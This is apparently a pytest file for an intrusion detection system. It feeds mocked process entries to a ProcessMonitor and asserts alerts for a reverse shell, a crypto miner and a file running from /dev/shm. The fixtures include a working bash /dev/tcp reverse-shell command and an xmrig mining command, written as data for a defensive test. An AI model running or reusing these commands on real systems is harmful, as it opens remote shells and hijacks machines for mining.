import asyncio
import pytest
from unittest.mock import patch

from ids.engine.dispatcher import EventDispatcher
from ids.monitors.process import ProcessMonitor
from ids.models.events import Severity

@pytest.mark.asyncio
async def test_process_monitor_detections():
    """
    Test that the ProcessMonitor detects reverse shells, crypto miners, 
    and suspicious paths by mocking the /proc parser.
    """
    dispatcher = EventDispatcher()
    
    # Track emitted events
    emitted_events = []
    async def event_catcher(event):
        emitted_events.append(event)
        
    dispatcher.subscribe(event_catcher)
    await dispatcher.start()
    
    # Initialize monitor with a very fast interval for testing
    monitor = ProcessMonitor(dispatcher, config={"interval": 0.1})
    
    # Fake processes simulating data read from /proc
    mock_processes = [
        # Normal process
        {"pid": 100, "name": "systemd", "cmdline": "/sbin/init", "exe": "/usr/lib/systemd/systemd"},
        # Reverse shell payload
        {"pid": 101, "name": "bash", "cmdline": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "exe": "/bin/bash"},
        # Crypto miner
        {"pid": 102, "name": "xmrig", "cmdline": "./xmrig -o stratum+tcp://pool.com:3333", "exe": "/opt/miner/xmrig"},
        # Suspicious path execution (malware hiding in /dev/shm)
        {"pid": 103, "name": "payload", "cmdline": "./payload", "exe": "/dev/shm/.hidden_malware"}
    ]
    
    # Patch the synchronous method to return our fake processes instead of reading the real OS
    with patch.object(monitor, '_scan_proc_fs_sync', return_value=mock_processes):
        await monitor.start()
        
        # Give the async loop a moment to run and process the mocked data
        await asyncio.sleep(0.2)
        await monitor.stop()
        
    await dispatcher.stop()
    
    # We should have 3 alerts (Reverse Shell, Crypto Miner, Suspicious Path). 
    # Process 100 (systemd) should be ignored.
    assert len(emitted_events) == 3
    
    event_types = {e.event_type: e for e in emitted_events}
    
    assert "REVERSE_SHELL" in event_types
    assert event_types["REVERSE_SHELL"].severity == Severity.CRITICAL
    assert event_types["REVERSE_SHELL"].pid == 101
    
    assert "CRYPTO_MINER" in event_types
    assert event_types["CRYPTO_MINER"].severity == Severity.HIGH
    assert event_types["CRYPTO_MINER"].pid == 102
    
    assert "SUSPICIOUS_PATH" in event_types
    assert event_types["SUSPICIOUS_PATH"].severity == Severity.HIGH
    assert event_types["SUSPICIOUS_PATH"].pid == 103